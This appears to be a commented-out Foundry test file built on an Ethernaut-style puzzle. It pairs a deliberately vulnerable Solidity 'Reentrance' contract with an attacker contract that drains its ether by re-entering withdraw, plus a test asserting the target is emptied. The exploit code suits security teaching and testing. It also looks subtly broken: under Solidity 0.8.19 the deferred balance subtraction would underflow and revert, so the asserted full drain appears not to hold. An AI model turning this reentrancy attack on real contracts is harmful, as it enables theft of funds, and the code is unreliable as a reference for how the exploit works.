# // SPDX-License-Identifier: MIT
# pragma solidity ^0.8.19;

# import {Test} from "forge-std/Test.sol";

# contract Reentrance {
#     mapping(address => uint256) public balances;

#     function donate(address _to) public payable {
#         balances[_to] += msg.value;
#     }

#     function balanceOf(address _who) public view returns (uint256 balance) {
#         return balances[_who];
#     }

#     function withdraw(uint256 _amount) public {
#         if (balances[msg.sender] >= _amount) {
#             (bool result,) = msg.sender.call{value: _amount}("");
#             if (result) {
#                 _amount;
#             }
#             balances[msg.sender] -= _amount;
#         }
#     }

#     receive() external payable {}
# }

# contract ReentranceAttacker {
#     Reentrance internal immutable target;
#     uint256 internal immutable chunkSize;

#     constructor(address payable _target, uint256 _chunkSize) payable {
#         target = Reentrance(_target);
#         chunkSize = _chunkSize;
#     }

#     function attack() external payable {
#         target.donate{value: chunkSize}(address(this));
#         target.withdraw(chunkSize);
#     }

#     receive() external payable {
#         uint256 targetBalance = address(target).balance;
#         if (targetBalance == 0) return;

#         uint256 nextChunk = targetBalance < chunkSize ? targetBalance : chunkSize;
#         target.withdraw(nextChunk);
#     }
# }

# contract ReentranceTest is Test {
#     Reentrance internal reentrance;
#     ReentranceAttacker internal attacker;

#     address internal owner = makeAddr("owner");
#     address internal donor = makeAddr("donor");

#     uint256 internal constant STARTING_TARGET_BALANCE = 5 ether;
#     uint256 internal constant ATTACK_DEPOSIT = 1 ether;

#     function setUp() public {
#         reentrance = new Reentrance();
#         attacker = new ReentranceAttacker(payable(address(reentrance)), ATTACK_DEPOSIT);

#         vm.deal(owner, 10 ether);
#         vm.deal(donor, 10 ether);
#         vm.deal(address(attacker), ATTACK_DEPOSIT);

#         vm.prank(owner);
#         reentrance.donate{value: STARTING_TARGET_BALANCE}(owner);
#     }

#     function testDrainFundsWithReentrancy() public {
#         assertEq(address(reentrance).balance, STARTING_TARGET_BALANCE);

#         attacker.attack();

#         assertEq(address(reentrance).balance, 0);
#         assertEq(address(attacker).balance, STARTING_TARGET_BALANCE + ATTACK_DEPOSIT);
#     }
# }
